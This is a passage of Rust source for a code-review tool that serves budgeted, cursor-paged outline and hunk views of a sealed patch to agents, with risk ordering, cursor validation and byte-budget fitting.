//! Budgeted views of one sealed review, for agents (expert circle 2026-10-28, Tier 1).
//!
//! An agent should learn where to look before it reads anything large. [`outline`] lists every
//! file in review-risk order with its hunks' addresses, headings and counts, and no line text.
//! [`hunks`] returns chosen hunks, verbatim, by address or by path. Both carry the review's seal,
//! keep every answer within a byte budget, and continue through a cursor that is bound to the
//! patch, to the selection and to the listing the engine made of them, so a page can never be
//! mixed with another patch's, another selection's or another engine's.
//!
//! The views read the sealed review and change nothing in it: a hunk is returned line for line
//! as `review.v0` holds it, and a hunk too large for one page is continued at a line, never cut
//! inside one.

use deep_diff_forge_core::{InputSeal, PatchHunk, PatchLineKind, ReviewFile};
use deep_diff_forge_patch::SealedReview;
use serde_json::{Value, json};

/// The budget when the caller names none: about 16k tokens of JSON.
pub const DEFAULT_MAX_BYTES: usize = 64 * 1024;
/// The smallest budget accepted; below it a page could not hold its own envelope.
pub const MIN_MAX_BYTES: usize = 1024;
/// The largest budget accepted.
pub const MAX_MAX_BYTES: usize = 16 * 1024 * 1024;

/// Bytes kept back for a page's envelope (schema, seal, cursor, counts).
const ENVELOPE_BYTES: usize = 512;

/// The most bytes of a hunk's `@@` heading a view carries. A heading is free text after the
/// ranges, so without a cap one 200 KB heading made every page of its hunk 200 KB (bug hunt
/// 2026-10-28, H2-04); `review.v0` keeps the whole heading.
const SECTION_VIEW_BYTES: usize = 256;

/// Run `view` with an inner budget of `max_bytes / copies` bytes (the answer is emitted
/// `copies` times over), and again with a smaller one while the
/// answer as the caller emits it (`emitted`) is over `max_bytes`. A caller that wraps or
/// re-encodes an answer (MCP's escaped text copy, the CLI's pretty print) keeps the bound on
/// what it writes (bug hunt 2026-10-28, H2-06 and H5-02). Each retry shrinks the inner budget
/// in proportion to the overshoot and by at least a quarter, at most [`FIT_ATTEMPTS`] times
/// (a `review.change` retry re-reads Git), down to [`MIN_MAX_BYTES`]. A caller that may page
/// below it (`least`, at most [`STEP_FLOOR`], with a view of [`Bounds::least`] that low) then
/// fits by whole steps: it halves between `least` and the smallest budget tried for the largest
/// one whose answer fits, and returns the answer at `least`, its first step alone, when none
/// does (register KI-276, round 2: before, the adapter stopped at [`MIN_MAX_BYTES`] and returned
/// a page of three short lines where two would have fitted). Above the request floor the first
/// answer that fits is returned, as released: it need not hold the most steps that would fit
/// (a page keeps back a fixed room for its envelope), since finding them costs a view for each
/// halving of the budget. A caller with `least` at [`MIN_MAX_BYTES`] gets the answers as released.
///
/// # Errors
/// Whatever `view` returns.
pub fn fit_emitted<E>(
    max_bytes: usize,
    copies: usize,
    least: usize,
    emitted: impl Fn(&Value) -> usize,
    mut view: impl FnMut(usize) -> Result<Value, E>,
) -> Result<Value, E> {
    let fits = |answer: &Value| emitted(answer) <= max_bytes;
    let start = max_bytes / copies.max(1);
    let mut inner = start.clamp(MIN_MAX_BYTES, max_bytes.max(MIN_MAX_BYTES));
    let mut over = (inner, None);
    for _ in 0..FIT_ATTEMPTS {
        let answer = view(inner)?;
        let size = emitted(&answer);
        if size <= max_bytes {
            return Ok(answer);
        }
        over = (inner, Some(answer));
        if inner == MIN_MAX_BYTES {
            break;
        }
        let proportional = inner.saturating_mul(max_bytes) / size;
        inner = proportional.min(inner - inner / 4).max(MIN_MAX_BYTES);
    }
    let (high, answer) = over;
    let Some(answer) = answer else {
        return view(high);
    };
    if least >= high || least >= MIN_MAX_BYTES {
        return Ok(answer);
    }
    let first = view(least)?;
    if !fits(&first) {
        return Ok(first);
    }
    let (mut low, mut high, mut best) = (least, high, first);
    while high - low > 1 {
        let mid = low + (high - low) / 2;
        let answer = view(mid)?;
        if fits(&answer) {
            low = mid;
            best = answer;
        } else {
            high = mid;
        }
    }
    Ok(best)
}

/// The smallest inner budget a caller in this process may page a view at ([`Bounds::least`]):
/// the bytes kept back for a page's envelope, so that a page at it holds its first step alone
/// (one outline entry with its first hunk, one hunk continued, one hunk's header with its first
/// line, or one line continued).
pub const STEP_FLOOR: usize = ENVELOPE_BYTES;

/// How a caller pages a view: the smallest `max_bytes` it accepts, and the bytes of the members
/// it adds to the page after (`review.change`'s `acquisition`), kept out of the page's room.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Bounds {
    /// The smallest `max_bytes` accepted: [`MIN_MAX_BYTES`] for a request, down to
    /// [`STEP_FLOOR`] for an in-process caller that fits a page by whole steps.
    pub least: usize,
    /// The bytes the caller adds to the page as written.
    pub reserve: usize,
}

impl Bounds {
    /// A request's bounds: the documented range, nothing added.
    pub const REQUEST: Self = Self {
        least: MIN_MAX_BYTES,
        reserve: 0,
    };
}

/// How many times [`fit_emitted`] runs a view at most.
pub const FIT_ATTEMPTS: usize = 8;

/// Which hunks [`hunks`] returns.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Selection {
    /// Every hunk, files in review-risk order.
    All,
    /// These hunks, by address, in the order given.
    Addresses(Vec<String>),
    /// Every hunk of these files, in the order given.
    Paths(Vec<String>),
}

/// A page request: the byte budget, and where the previous page stopped.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Page {
    /// The most bytes one answer may take (serialized JSON).
    pub max_bytes: usize,
    /// The previous page's `next_cursor`, or `None` for the first page.
    pub cursor: Option<String>,
}

impl Default for Page {
    fn default() -> Self {
        Self {
            max_bytes: DEFAULT_MAX_BYTES,
            cursor: None,
        }
    }
}

/// The most rendered bytes of a requested address or path an error repeats. Bug hunt 2026-11-01:
/// before, the whole name was repeated, and `display_safe` writes each 3-byte bidi character as
/// the 8-byte `\u{202e}`, so one 81 MB path came back as a 243 MB error line.
const ECHO_BYTES: usize = 1024;

/// Why a view was refused. Each is a mistake in the request, never in the patch.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ViewError {
    /// `max_bytes` is outside [`MIN_MAX_BYTES`]..=[`MAX_MAX_BYTES`].
    Budget(usize),
    /// The cursor is malformed, belongs to another patch, selection or engine, or points outside
    /// the selection.
    Cursor(String),
    /// No hunk of this patch has the address.
    UnknownAddress(String),
    /// No file of this patch has the path.
    UnknownPath(String),
}

impl std::fmt::Display for ViewError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Budget(n) => write!(
                f,
                "max_bytes {n} is outside {MIN_MAX_BYTES}..={MAX_MAX_BYTES}"
            ),
            Self::Cursor(why) => write!(f, "invalid cursor: {why}"),
            Self::UnknownAddress(a) => write!(
                f,
                "no hunk of this patch has the address {}",
                deep_diff_forge_core::display_safe_bounded(a, ECHO_BYTES)
            ),
            Self::UnknownPath(p) => write!(
                f,
                "no file of this patch has the path {}",
                deep_diff_forge_core::display_safe_bounded(p, ECHO_BYTES)
            ),
        }
    }
}

impl std::error::Error for ViewError {}

/// What one scan of a file gives a view: its score, its signals, and for each hunk that holds
/// evidence the signals found in it (a bit for each place in `EvidenceSignal::ALL`).
struct FileScan {
    score: u32,
    signals: Vec<&'static str>,
    hunks: std::collections::HashMap<deep_diff_forge_core::HunkId, u32>,
}

/// The scans of a review for one view: each file is scanned once, when it is first asked for,
/// as `rank` scans it (with its share of the patch's carried reading,
/// [`deep_diff_forge_graph::CarriedShares`], worked out from the whole patch, so the labels do
/// not depend on what is listed), so a view never disagrees with the rank.
///
/// A view that lists every file (the outline, and all hunks in risk order) needs each file's
/// score, so it scans each file whole and takes the labels of its hunks from that one scan:
/// before, such a view scanned a hunk once for the file's score and again for the hunk's
/// labels, and an outline cost twice what the rank cost (second independent review of the
/// integrity signals, IR2-H-5). A view of hunks picked by address or by path needs no score:
/// it scans the hunks it shows and no others ([`shown_labels`]).
struct Scans<'a> {
    files: &'a [ReviewFile],
    shares: deep_diff_forge_graph::CarriedShares,
    done: Vec<std::cell::OnceCell<FileScan>>,
    /// For each file, the hunks that are read together with another hunk of it
    /// (`deep_diff_forge_graph::joined_hunks`), found when first asked for.
    joined: Vec<std::cell::OnceCell<Vec<bool>>>,
    /// For each file, the kinds it is read as (`deep_diff_forge_graph::FileKinds`), worked
    /// out when first asked for: once for a file, however many of its hunks a view shows.
    kinds: Vec<std::cell::OnceCell<deep_diff_forge_graph::FileKinds>>,
    /// For each file, whether the reading of release 0.8.4 reads some of its hunks as one
    /// text (`deep_diff_forge_graph::HunkLabels::read_together`), found when first asked for.
    together: Vec<std::cell::OnceCell<bool>>,
}

impl<'a> Scans<'a> {
    fn of(files: &'a [ReviewFile]) -> Self {
        Self {
            files,
            shares: deep_diff_forge_graph::CarriedShares::of(files),
            done: files.iter().map(|_| std::cell::OnceCell::new()).collect(),
            joined: files.iter().map(|_| std::cell::OnceCell::new()).collect(),
            kinds: files.iter().map(|_| std::cell::OnceCell::new()).collect(),
            together: files.iter().map(|_| std::cell::OnceCell::new()).collect(),
        }
    }

    /// Whether the reading of release 0.8.4 reads hunks of file `index` as one text (the file
    /// is one the patch creates in more than one hunk), or the file is one of several sections
    /// of its path that are also read as one file. That reading goes from hunk to hunk
    /// within the bound the files of the patch share, so the labels of its hunks are those of
    /// the scan of the file, which reads it with its share.
    fn read_together(&self, index: usize) -> bool {
        *self.together[index].get_or_init(|| {
            deep_diff_forge_graph::HunkLabels::new(&self.files[index]).read_together() > 1
                || self.shares.joined_across_sections(index)
        })
    }

    /// The kinds file `index` is read as. For a file whose name gives no language they come
    /// from a pass over every hunk of the file, so they are found once and kept: a view of
    /// many hunks of such a file by path found them again for each hunk, and cost the square
    /// of the number of hunks (eighth independent review, IR8-M-2: 26 s for a page of 2,768
    /// hunks that had cost 0.3 s).
    fn kinds(&self, index: usize) -> &deep_diff_forge_graph::FileKinds {
        self.kinds[index].get_or_init(|| deep_diff_forge_graph::FileKinds::of(&self.files[index]))
    }

    /// Whether `hunk` of file `index` is read together with another hunk of that file: Git
    /// must put the two one straight after the other, or their positions say it does, and
    /// then the evidence of a hunk is not the evidence of that hunk read alone.
    fn joined(&self, index: usize, hunk: usize) -> bool {
        self.joined[index]
            .get_or_init(|| deep_diff_forge_graph::joined_hunks(&self.files[index]))
            .get(hunk)
            .copied()
            .unwrap_or(false)
    }

    /// The scan of file `index`, made now if it has not been.
    fn file(&self, index: usize) -> &FileScan {
        self.done[index].get_or_init(|| {
            let assessment = deep_diff_forge_graph::assess_file_in_patch(
                &self.files[index],
                &self.shares,
                index,
            );
            let mut hunks = std::collections::HashMap::new();
            for item in &assessment.evidence {
                let place = deep_diff_forge_graph::EvidenceSignal::ALL
                    .iter()
                    .position(|signal| *signal == item.signal)
                    .unwrap_or(0);
                *hunks.entry(item.hunk).or_insert(0u32) |= 1 << place;
            }
            FileScan {
                score: assessment.score,
                signals: assessment.signals.iter().map(|s| s.label()).collect(),
                hunks,
            }
        })
    }

    /// The labels of the evidence in `hunk` of file `index`, in the order of
    /// `EvidenceSignal::ALL`: what `hunk_signals` gives, without a second scan of a file that
    /// was scanned whole.
    fn labels(&self, index: usize, hunk: &PatchHunk) -> Vec<&'static str> {
        let bits = self.file(index).hunks.get(&hunk.id).copied().unwrap_or(0);
        deep_diff_forge_graph::EvidenceSignal::ALL
            .iter()
            .enumerate()
            .filter(|(place, _)| bits & (1 << place) != 0)
            .map(|(_, signal)| signal.label())
            .collect()
    }
}

/// The labels of the evidence in hunk `hunk` of file `index`, for a view that shows it: from
/// the scan of its file when the view scanned every file for its order (`whole`), and else
/// from a scan of that hunk alone. A hunk that is read together with other hunks of its file
/// (a file created as several hunks, hunks that touch, hunks of added lines only) has no
/// scan of its own. When the view shows that one hunk and no other (`single`), the texts it
/// stands in are read and nothing else of the file; else its labels come from the one scan
/// of its file, which is then made once for all such hunks of the file. A `git diff` with
/// context lines writes no such hunks; a `git diff -U0` does (each of its hunks of added
/// lines goes on from the last hunk that ends the file), and there a view of one hunk costs
/// one reading of the run that hunk is in, where the scan of the file reads every hunk alone
/// as well (seventh independent review, IR7-L-2).
///
/// The hunks of a file that the reading of release 0.8.4 reads as one text (a file the patch
/// creates in more than one hunk, [`Scans::read_together`]) are read as joined hunks are: from
/// the scan of the file, or for a view of that one hunk with the file's share of the patch's
/// carried reading (`deep_diff_forge_graph::hunk_signals_in_patch`), so that its labels are
/// those `rank` gives it.
///
/// Review V3 round 10, VD3R10-M-1, and the third independent review, IR3-L-1: a view of one
/// hunk picked by its address took the labels from a scan of the whole file, so it paid for
/// every other hunk of that file (1.8 s for a one-line hunk beside a hostile one that the
/// view did not show; before the scans were shared, 0.00 s).
fn shown_labels(
    scans: &Scans,
    whole: bool,
    single: bool,
    index: usize,
    hunk: usize,
) -> Vec<&'static str> {
    let file = &scans.files[index];
    let joined = scans.joined(index, hunk) || scans.read_together(index);
    let signals = if whole || (joined && !single) {
        return scans.labels(index, &file.patch_twin.hunks[hunk]);
    } else if joined {
        deep_diff_forge_graph::hunk_signals_in_patch(file, hunk, &scans.shares, index)
    } else {
        deep_diff_forge_graph::hunk_signals_alone(file, hunk, scans.kinds(index))
    };
    signals
        .unwrap_or_default()
        .into_iter()
        .map(deep_diff_forge_graph::EvidenceSignal::label)
        .collect()
}

/// Files in review-risk order (highest first, then by path), as `rank` orders them.
fn risk_order(scans: &Scans) -> Vec<(usize, u32, Vec<&'static str>)> {
    let files = scans.files;
    let mut order: Vec<(usize, u32, Vec<&'static str>)> = (0..files.len())
        .map(|i| {
            let scan = scans.file(i);
            (i, scan.score, scan.signals.clone())
        })
        .collect();
    order.sort_by(|a, b| {
        b.1.cmp(&a.1)
            .then_with(|| files[a.0].path.cmp(&files[b.0].path))
    });
    order
}

fn seal_members(seal: &InputSeal) -> (Value, Value) {
    (
        json!(seal.input_sha256),
        json!({"name": InputSeal::TOOL_NAME, "version": seal.tool_version}),
    )
}

fn line_counts(hunk: &PatchHunk) -> (usize, usize) {
    hunk.lines
        .iter()
        .fold((0, 0), |(a, d), line| match line.kind {
            PatchLineKind::Added => (a + 1, d),
            PatchLineKind::Removed => (a, d + 1),
            PatchLineKind::Context => (a, d),
        })
}

/// A hunk's header facts, without its lines.
/// `address` is the hunk's ([`PatchHunk::address`]), computed by the caller with its file's
/// others.
fn hunk_head(
    hunk: &PatchHunk,
    evidence: &[&'static str],
    address: &str,
) -> serde_json::Map<String, Value> {
    let (old_lines, new_lines) = hunk.counts();
    let (additions, deletions) = line_counts(hunk);
    let mut hazards: Vec<&str> = Vec::new();
    for line in &hunk.lines {
        for hazard in deep_diff_forge_core::text_hazards(&line.text) {
            if !hazards.contains(&hazard) {
                hazards.push(hazard);
            }
        }
    }
    let (section, section_truncated) = match hunk.section.as_deref() {
        Some(text) if text.len() > SECTION_VIEW_BYTES => {
            let end = (0..=SECTION_VIEW_BYTES)
                .rev()
                .find(|&i| text.is_char_boundary(i))
                .unwrap_or(0);
            (Some(&text[..end]), true)
        }
        other => (other, false),
    };
    // An object literal is always an object; the empty map is only the other arm (T-18c).
    let mut map = match json!({
        "address": address,
        "old_start": hunk.old_start,
        "old_lines": old_lines,
        "new_start": hunk.new_start,
        "new_lines": new_lines,
        "section": section,
        "additions": additions,
        "deletions": deletions,
    }) {
        Value::Object(map) => map,
        _ => serde_json::Map::new(),
    };
    if !hazards.is_empty() {
        map.insert("hazards".into(), json!(hazards));
    }
    if !evidence.is_empty() {
        map.insert("evidence".into(), json!(evidence));
    }
    if section_truncated {
        map.insert("section_truncated".into(), json!(true));
    }
    map
}

/// One line as `review.v0` writes it.
fn line_json(line: &deep_diff_forge_core::PatchLine) -> Value {
    let mut value = json!({
        "kind": match line.kind {
            PatchLineKind::Context => "context",
            PatchLineKind::Added => "added",
            PatchLineKind::Removed => "removed",
        },
        "old_line": line.old_line,
        "new_line": line.new_line,
        "text": line.text,
    });
    if line.no_newline {
        value["no_newline"] = json!(true);
    }
    if line.lossy {
        value["lossy"] = json!(true);
    }
    let hazards = deep_diff_forge_core::text_hazards(&line.text);
    if !hazards.is_empty() {
        value["hazards"] = json!(hazards);
    }
    value
}

/// The bytes `value` takes as emitted: every sink writes serde's text through
/// [`json_line_safe`](deep_diff_forge_core::json_line_safe), whose escapes can lengthen it.
fn size(value: &Value) -> usize {
    deep_diff_forge_core::json_line_safe(&value.to_string()).len()
}

/// What a cursor is bound to besides the patch: the selection it pages ([`selection_key`]) and
/// the listing this engine made of it ([`outline_engine`], [`units_engine`]), each as 16 hex
/// digits of a SHA-256.
struct Binding {
    selection: String,
    engine: String,
}

/// The refusal of a cursor whose listing this engine does not make: its pages and this engine's
/// would list some item twice and another never (KI-277).
const ANOTHER_ENGINE: &str =
    "it belongs to another engine; ask for the first page again, without a cursor";

/// The refusal of a cursor in the form releases up to 0.11.1 wrote (`<patch>.<8 hex>.<item>.
/// <inner>`), which binds no engine: it is never read.
const OLD_FORM: &str = "it belongs to another engine (a cursor of release 0.11.1 or earlier); ask for the first page again, without a cursor";

/// `bytes` into `hasher` as `<decimal length>:<bytes>`, so a sequence of fields has one reading.
fn put(hasher: &mut deep_diff_forge_core::Sha256, bytes: &[u8]) {
    hasher.update(bytes.len().to_string().as_bytes());
    hasher.update(b":");
    hasher.update(bytes);
}

/// The first 16 hex digits of what `hasher` took.
fn short_hex(hasher: deep_diff_forge_core::Sha256) -> String {
    let mut hex = hasher.finish_hex();
    hex.truncate(16);
    hex
}

/// The key of a selection: its kind and each name, length-prefixed, so two selections share a key
/// only when they are the same names in the same order (up to the 64 bits kept). Before (KI-277, "read, not shown"), the
/// names were joined by a newline, and `["a", "b"]` and `["a\nb"]` shared one.
fn selection_key(kind: &str, names: &[&str]) -> String {
    let mut hasher = deep_diff_forge_core::Sha256::new();
    put(&mut hasher, b"deep-diff-forge.view-selection.1");
    put(&mut hasher, kind.as_bytes());
    for name in names {
        put(&mut hasher, name.as_bytes());
    }
    short_hex(hasher)
}

/// A hasher of a listing, started with a scorer's identity (in production
/// [`deep_diff_forge_graph::scorer_sha256`], the digest `diff.diagnostics` cursors bind).
fn engine_hasher(scorer: &str) -> deep_diff_forge_core::Sha256 {
    let mut hasher = deep_diff_forge_core::Sha256::new();
    put(&mut hasher, b"deep-diff-forge.view-listing.2");
    put(&mut hasher, scorer.as_bytes());
    hasher
}

/// One file of an outline listing as its engine part reads it: what its entry shows of the order
/// (path, score, signals) and, in order, the address of every hunk a position can point at.
struct Listed<'a> {
    path: &'a str,
    score: u32,
    signals: &'a [&'static str],
    hunks: Vec<String>,
}

/// The listing of an outline in the engine's order ([`risk_order`]), as [`outline_engine`] reads
/// it.
fn outline_listing<'a>(
    files: &'a [ReviewFile],
    order: &'a [(usize, u32, Vec<&'static str>)],
) -> Vec<Listed<'a>> {
    order
        .iter()
        .map(|(index, score, signals)| {
            let file = &files[*index];
            Listed {
                path: &file.path,
                score: *score,
                signals,
                hunks: file_addresses(file),
            }
        })
        .collect()
}

/// The address of every hunk of `file`, in order, its path hashed once for the file
/// ([`PatchHunk::address_prefix`]): the work is linear in the file's bytes, where an address
/// computed whole for each hunk hashed the path once a hunk (closing 2, Vesper: 2 s an outline
/// page for a 32,768-byte path and 4,000 hunks).
fn file_addresses(file: &ReviewFile) -> Vec<String> {
    let prefix = PatchHunk::address_prefix(&file.path);
    file.patch_twin
        .hunks
        .iter()
        .map(|hunk| hunk.address_after(&prefix))
        .collect()
}

/// The address of each unit, its file's path hashed once for each file it names.
fn unit_addresses(files: &[ReviewFile], units: &[(usize, usize)]) -> Vec<String> {
    let mut prefixes: Vec<Option<deep_diff_forge_core::Sha256>> = vec![None; files.len()];
    units
        .iter()
        .map(|&(f, h)| {
            let prefix =
                prefixes[f].get_or_insert_with(|| PatchHunk::address_prefix(&files[f].path));
            files[f].patch_twin.hunks[h].address_after(prefix)
        })
        .collect()
}

/// The engine part of an outline cursor: the scorer's identity, then file by file in listing
/// order its path, score, signals and the addresses of its hunks in order. An outline position is
/// a file's place in this listing and a hunk's place in that file; a hunk's address is the one the
/// documents print, the SHA-256 of its path, its ranges and every line of it, so two listings
/// that give a position another hunk, or show another path, score or signal at it, have different
/// engine parts (up to the 64 bits kept). The order depends on the scorer (the graph crate's
/// sources) and on what it reads (the parse and the core crate's helpers, which no digest covers):
/// binding the listing itself binds whatever of them changed it. Nothing else moves it: the scan
/// reads no file, no environment and no clock.
fn outline_engine(scorer: &str, files: &[Listed]) -> String {
    let mut hasher = engine_hasher(scorer);
    for file in files {
        put(&mut hasher, file.path.as_bytes());
        put(&mut hasher, file.score.to_string().as_bytes());
        put(&mut hasher, file.signals.len().to_string().as_bytes());
        for signal in file.signals {
            put(&mut hasher, signal.as_bytes());
        }
        put(&mut hasher, file.hunks.len().to_string().as_bytes());
        for address in &file.hunks {
            put(&mut hasher, address.as_bytes());
        }
    }
    short_hex(hasher)
}

/// The engine part of a hunks cursor: the scorer's identity, then the address of every unit in
/// order. A hunks position is a unit's place in the selection and a line's place in that hunk;
/// the address covers the hunk's path, ranges and lines, so a listing that gives a position
/// another hunk or another line has another engine part (up to the 64 bits kept). The order of
/// every hunk ([`Selection::All`]) is the engine's risk order; a selection by name is in the
/// patch's order, which the parse decides.
fn units_engine<'a>(scorer: &str, addresses: impl IntoIterator<Item = &'a str>) -> String {
    let mut hasher = engine_hasher(scorer);
    for address in addresses {
        put(&mut hasher, address.as_bytes());
    }
    short_hex(hasher)
}

/// The binding of an outline: its selection key and its engine part.
fn outline_binding(files: &[ReviewFile], order: &[(usize, u32, Vec<&'static str>)]) -> Binding {
    listing_binding(&outline_listing(files, order))
}

/// The binding of an outline's listing (whose addresses the page then shows).
fn listing_binding(listing: &[Listed]) -> Binding {
    Binding {
        selection: selection_key("outline", &[]),
        engine: outline_engine(deep_diff_forge_graph::scorer_sha256(), listing),
    }
}

/// The binding of a listing of hunks: its selection key and its engine part.
#[cfg(test)]
fn units_binding(files: &[ReviewFile], units: &[(usize, usize)], key: String) -> Binding {
    addresses_binding(&unit_addresses(files, units), key)
}

/// The binding of a listing of hunks whose units' addresses are `addresses`.
fn addresses_binding(addresses: &[String], key: String) -> Binding {
    Binding {
        selection: key,
        engine: units_engine(
            deep_diff_forge_graph::scorer_sha256(),
            addresses.iter().map(String::as_str),
        ),
    }
}

/// A cursor: `<16 hex of the seal>.<selection key>-<engine part>.<item>.<inner>`, the item and
/// the position inside it where the next page starts. It continues a listing only on an engine
/// whose listing gives every position the same unit ([`Binding`]); the four dot-separated
/// fields are those of the form before, whose second field was 8 hex digits of the selection
/// alone.
fn cursor(seal: &InputSeal, binding: &Binding, item: usize, inner: usize) -> String {
    format!(
        "{}.{}-{}.{item}.{inner}",
        &seal.input_sha256[..16],
        binding.selection,
        binding.engine
    )
}

/// Not part of the API, and may change: the cursor an outline page of `review` mints at file
/// `item` of the listing, hunk `inner` (a test that needs a cursor of a patch too small to page).
#[doc(hidden)]
#[must_use]
pub fn outline_cursor(review: &SealedReview, item: usize, inner: usize) -> String {
    let files = review.files();
    let order = risk_order(&Scans::of(files));
    let binding = outline_binding(files, &order);
    cursor(review.seal(), &binding, item, inner)
}

/// `over_budget: true` on `answer` if and only if `answer` without it, as emitted, is larger
/// than `max_bytes`; any mark it carried is dropped first. A page makes progress, so one whose
/// smallest step (one outline entry with its first hunk or one hunk continued; one hunk's header
/// with its first line or one line continued; with the page's own members) is larger than the
/// budget holds that step alone, over the budget, and, if more items remain, `next_cursor`
/// continues after that step; otherwise it is null. A caller that adds members to a page (`review.change`'s `acquisition`) marks the final answer with it.
/// Before (register KI-276), nothing in such a page marked it.
pub fn mark_over_budget(answer: &mut Value, max_bytes: usize) {
    if let Some(members) = answer.as_object_mut() {
        members.remove("over_budget");
    }
    if size(answer) > max_bytes {
        answer["over_budget"] = json!(true);
    }
}

/// The `(item, inner)` position a page starts at. A cursor must belong to this patch, this
/// selection and this engine's listing (up to the 64 bits of each field kept), with canonical
/// decimal positions, an `item` inside the selection, and an `inner` position that is `0` or
/// inside that item (`inner_len(item)` is its length, or `None` past the selection's end).
/// Anything else is refused rather than answered: skipping past the end would report unseen
/// lines or hunks as complete, and a position in another engine's listing lists one item twice
/// and another never. A position inside the listing is served from there whether or not a page
/// issued it: a cursor is a position, not a proof of what was read (round 2, Vesper H1: a client
/// that alters its own cursor changes only what it is itself shown).
fn resume(
    page: &Page,
    least: usize,
    seal: &InputSeal,
    binding: &Binding,
    inner_len: impl Fn(usize) -> Option<usize>,
) -> Result<(usize, usize), ViewError> {
    if !(least.max(STEP_FLOOR)..=MAX_MAX_BYTES).contains(&page.max_bytes) {
        return Err(ViewError::Budget(page.max_bytes));
    }
    let Some(text) = page.cursor.as_deref() else {
        return Ok((0, 0));
    };
    let parts: Vec<&str> = text.split('.').collect();
    let [patch, bound, item, inner] = parts[..] else {
        return Err(ViewError::Cursor(
            "expected four dot-separated fields".into(),
        ));
    };
    if patch != &seal.input_sha256[..16] {
        return Err(ViewError::Cursor("it belongs to another patch".into()));
    }
    let hex = |s: &str, n: usize| s.len() == n && s.bytes().all(|b| b.is_ascii_hexdigit());
    match bound.split_once('-') {
        Some((picked, engine)) if hex(picked, 16) && hex(engine, 16) => {
            if picked != binding.selection {
                return Err(ViewError::Cursor("it belongs to another selection".into()));
            }
            if engine != binding.engine {
                return Err(ViewError::Cursor(ANOTHER_ENGINE.into()));
            }
        }
        None if hex(bound, 8) => return Err(ViewError::Cursor(OLD_FORM.into())),
        _ => return Err(ViewError::Cursor("it belongs to another selection".into())),
    }
    let (Some(item), Some(inner)) = (position(item), position(inner)) else {
        return Err(ViewError::Cursor("its positions are not numbers".into()));
    };
    match inner_len(item) {
        Some(len) if inner == 0 || inner < len => Ok((item, inner)),
        _ => Err(ViewError::Cursor(
            "its position is outside the selection".into(),
        )),
    }
}

/// A cursor position exactly as [`cursor`] writes it: ASCII digits, no sign, and no leading
/// zero except in `0` itself.
fn position(text: &str) -> Option<usize> {
    let canonical = !text.is_empty()
        && text.bytes().all(|b| b.is_ascii_digit())
        && (text == "0" || !text.starts_with('0'));
    canonical.then(|| text.parse().ok()).flatten()
}

/// `deep-diff-forge.review-outline.v0`: every file in review-risk order, each with its score,
/// signals, counts and hunks (address, ranges, heading, counts), and no line text.
///
/// # Errors
/// [`ViewError::Budget`] or [`ViewError::Cursor`] for a bad page request.
pub fn outline(review: &SealedReview, page: &Page) -> Result<Value, ViewError> {
    outline_within(review, page, Bounds::REQUEST)
}

/// [`outline`] within `bounds`: a smaller `max_bytes` for an in-process caller that fits by whole
/// steps, and room kept for members the caller adds.
///
/// # Errors
/// [`ViewError::Budget`] or [`ViewError::Cursor`] for a bad page request.
pub fn outline_within(
    review: &SealedReview,
    page: &Page,
    bounds: Bounds,
) -> Result<Value, ViewError> {
    let (files, seal) = (review.files(), review.seal());
    let scans = Scans::of(files);
    let order = risk_order(&scans);
    let listing = outline_listing(files, &order);
    let binding = listing_binding(&listing);
    let (start_file, start_hunk) = resume(page, bounds.least, seal, &binding, |item| {
        order
            .get(item)
            .map(|(index, _, _)| files[*index].patch_twin.hunks.len())
    })?;
    let (input_sha256, tool) = seal_members(seal);
    let hunk_total: usize = files.iter().map(|f| f.patch_twin.hunks.len()).sum();
    let (additions, deletions) = files
        .iter()
        .flat_map(|f| &f.patch_twin.hunks)
        .map(line_counts)
        .fold((0, 0), |(a, d), (x, y)| (a + x, d + y));
    let mut budget = page
        .max_bytes
        .saturating_sub(ENVELOPE_BYTES + bounds.reserve);
    let mut entries: Vec<Value> = Vec::new();
    let mut next = None;
    'files: for (position, (index, score, signals)) in order.iter().enumerate().skip(start_file) {
        let file = &files[*index];
        let first = if position == start_file {
            start_hunk
        } else {
            0
        };
        let mut entry = json!({
            "path": file.path,
            "hazards": deep_diff_forge_core::path_hazards(&file.path),
            "status": file.status.label(),
            "score": score,
            "signals": signals,
            "hunk_count": file.patch_twin.hunks.len(),
            "first_hunk": first,
            "hunks": [],
            "complete": true,
        });
        let mut used = size(&entry) + 1;
        for (h, hunk) in file.patch_twin.hunks.iter().enumerate().skip(first) {
            let head = Value::Object(hunk_head(
                hunk,
                &scans.labels(*index, hunk),
                &listing[position].hunks[h],
            ));
            let cost = size(&head) + 1;
            // A page always makes progress: its first hunk is listed even when it is over.
            let first_on_page = entries.is_empty() && h == first;
            if used + cost > budget && !first_on_page {
                if h > first {
                    entry["complete"] = json!(false);
                    entries.push(entry);
                }
                next = Some(cursor(seal, &binding, position, h));
                break 'files;
            }
            used += cost;
            if let Some(list) = entry["hunks"].as_array_mut() {
                list.push(head);
            }
        }
        if used > budget && !entries.is_empty() {
            next = Some(cursor(seal, &binding, position, first));
            break;
        }
        budget = budget.saturating_sub(used);
        entries.push(entry);
    }
    let listed = entries.len();
    let mut answer = json!({
        "schema": "deep-diff-forge.review-outline.v0",
        "input_sha256": input_sha256,
        "tool": tool,
        "summary": {
            "files": files.len(),
            "hunks": hunk_total,
            "additions": additions,
            "deletions": deletions,
        },
        "files": entries,
        "files_listed": listed,
        "next_cursor": next,
    });
    mark_over_budget(&mut answer, page.max_bytes.saturating_sub(bounds.reserve));
    Ok(answer)
}

/// `deep-diff-forge.review-hunks.v0`: the selected hunks, verbatim, each with its address, path,
/// ranges and heading. A hunk too large for the page is continued at a line (`line_offset`,
/// `complete: false`); a single line is never cut, so the only page over budget is one whose
/// first line alone exceeds it.
///
/// # Errors
/// [`ViewError`] for a bad page request, an unknown address or an unknown path.
pub fn hunks(
    review: &SealedReview,
    selection: &Selection,
    page: &Page,
) -> Result<Value, ViewError> {
    hunks_within(review, selection, page, Bounds::REQUEST)
}

/// [`hunks`] within `bounds` (see [`outline_within`]).
///
/// # Errors
/// [`ViewError`] for a bad page request, an unknown address or an unknown path.
pub fn hunks_within(
    review: &SealedReview,
    selection: &Selection,
    page: &Page,
    bounds: Bounds,
) -> Result<Value, ViewError> {
    hunks_with(review, &Scans::of(review.files()), selection, page, bounds)
}

/// [`hunks`], with the scans it makes left for the caller to see (a test looks at which files
/// were scanned whole).
fn hunks_with(
    review: &SealedReview,
    scans: &Scans,
